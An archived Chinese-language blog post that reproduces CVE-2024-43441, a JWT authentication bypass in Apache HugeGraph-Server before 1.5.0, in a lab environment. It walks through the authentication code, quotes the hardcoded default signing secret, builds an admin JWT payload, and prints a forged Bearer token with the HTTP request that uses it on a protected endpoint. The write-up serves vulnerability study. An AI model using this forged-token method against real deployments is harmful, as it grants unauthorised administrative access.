---
title: Apache HugeGraph-Server JWT 权限绕过
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2025/03/Apache-HugeGraph-Server-JWT-%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87
published_at: '2025-03-06'
archived_at: '2027-01-01'
category: 04-vuln-research
tags: []
summary: 看到p神的vulhub环境更新了，正好是个权限绕过，对这块不太熟复现一手 影响版本及编号Affected versions：>= 1.0.0, < 1.5.0 CVE-2024-43441 漏洞分析既然是权限绕过，那么就得分析鉴权，直接找login，在hugegraph-server下的hugegraph-api找到登...
license: 版权归原作者所有
content_hash: sha256:d5da5a02344ac71bb6a7ffcc3f4b3d9b940400f425df4f6ab33e72a597561bb0
---

> **原文标题**：Apache HugeGraph-Server JWT 权限绕过
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2025/03/Apache-HugeGraph-Server-JWT-%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87>
> **发布日期**：2025-03-06 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

看到p神的vulhub环境更新了，正好是个权限绕过，对这块不太熟复现一手

## 影响版本及编号

Affected versions：>= 1.0.0, < 1.5.0

CVE-2024-43441

## 漏洞分析

既然是权限绕过，那么就得分析鉴权，直接找login，在hugegraph-server下的hugegraph-api找到登录接口`src/main/java/org/apache/hugegraph/api/auth/LoginAPI.java` 但是奇怪的是无法走进这里生成token的逻辑，直接就进入了`AuthenticationFilter#filter` 中进行token的校验了，那么就可以先看一下校验，进入`authenticate` 方法，当设置好jwt格式的请求头后就会走到下面的jwt校验

```java
Authorization: Bearer ...
```

![image.png](./images/01.webp)

继续跟进来到下面的代码

```java
public HugeAuthenticator.User authenticate(Map<String, String> credentials)
        throws AuthenticationException {
    return this.authenticator().authenticate(credentials);
}
```

![image.png](./images/02.webp)

继续跟进

![image.png](./images/03.webp)

可以看到在这里进行了token的校验，由于我此时设置的是错误的jwt，所以就会校验失败

![image.png](./images/04.webp)

然后寻找jwt的构造，来到LoginAPI下，这里我设置了一个正确的jwt，不然没法断在这里，前面就会报错不正确的用户密码啥的

![image.png](./images/05.webp)

跟进来到下面

```java
public String loginUser(String username, String password) {
    try {
        return this.authManager.loginUser(username, password);
    } catch (AuthenticationException e) {
        throw new NotAuthorizedException(e.getMessage(), e);
    }
}
```

继续跟进

![image.png](./images/06.webp)

然后发现jwt的构造，一个payload，一个过期时间，jwt默认过期时间参数为exp

![image.png](./images/07.webp)

而payload分别是`*TOKEN_USER_NAME`* 和`*TOKEN_USER_ID*` 看看这两个常量的定义

![image.png](./images/08.webp)

所以构造payload的时候需要加入这两个，然后跟进`create`函数看看，发现还需要一个key

```java
public String create(Map<String, ?> payload, long expire) {
    return Jwts.builder()
               .setClaims(payload)
               .setExpiration(new Date(System.currentTimeMillis() + expire))
               .signWith(this.key, SignatureAlgorithm.HS256)
               .compact();
}
```

而这个key有默认的，这也是能伪造jwt的一个关键

```java
public static final ConfigOption<String> AUTH_TOKEN_SECRET =
        new ConfigOption<>(
                "auth.token_secret",
                "Secret key of HS256 algorithm.",
                disallowEmpty(),
                "FXQXbJtbCLxODc6tGci732pkH1cyf8Qg"
        );
```

先生成一个时间戳

![image.png](./images/09.webp)

然后构造jwt

```java
{
      "user_name": "admin",
      "user_id": "admin",
      "exp": 1740310428
}
```

![image.png](./images/10.webp)

利用这个token访问需要权限校验的接口

```java
GET /graphs HTTP/1.1
Host: 192.168.188.129:8080
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6,ca;q=0.5
Cache-Control: no-cache
Pragma: no-cache
Accept-Encoding: gzip, deflate
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 Edg/132.0.0.0
Upgrade-Insecure-Requests: 1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX25hbWUiOiJhZG1pbiIsInVzZXJfaWQiOiJhZG1pbiIsImV4cCI6MTc0MDMxMDQyOH0.CGGXx45be_ddqJV0vEFyk81TxOc8yqLJaOCieNqseG4
```

![image.png](./images/11.webp)

没有正确的token时

![image.png](./images/12.webp)

期间叫学弟也复现了一下，挺牛比我厉害哈哈哈

## 参考

<https://github.com/apache/incubator-hugegraph/commit/03b40a52446218c83e98cb43020e0593a744a246>

[vulhub/hugegraph/CVE-2024-43441/README.zh-cn.md at master · vulhub/vulhub](https://github.com/vulhub/vulhub/blob/master/hugegraph/CVE-2024-43441/README.zh-cn.md)

[阿里云漏洞库](https://avd.aliyun.com/detail?id=AVD-2024-43441&timestamp__1384=eqIxnDB7i=84lxGg=DyiDgj05GQZhPDkAeD)

[HugeGraph 内置用户权限与扩展权限配置及使用 | HugeGraph](https://hugegraph.incubator.apache.org/cn/docs/config/config-authentication/)
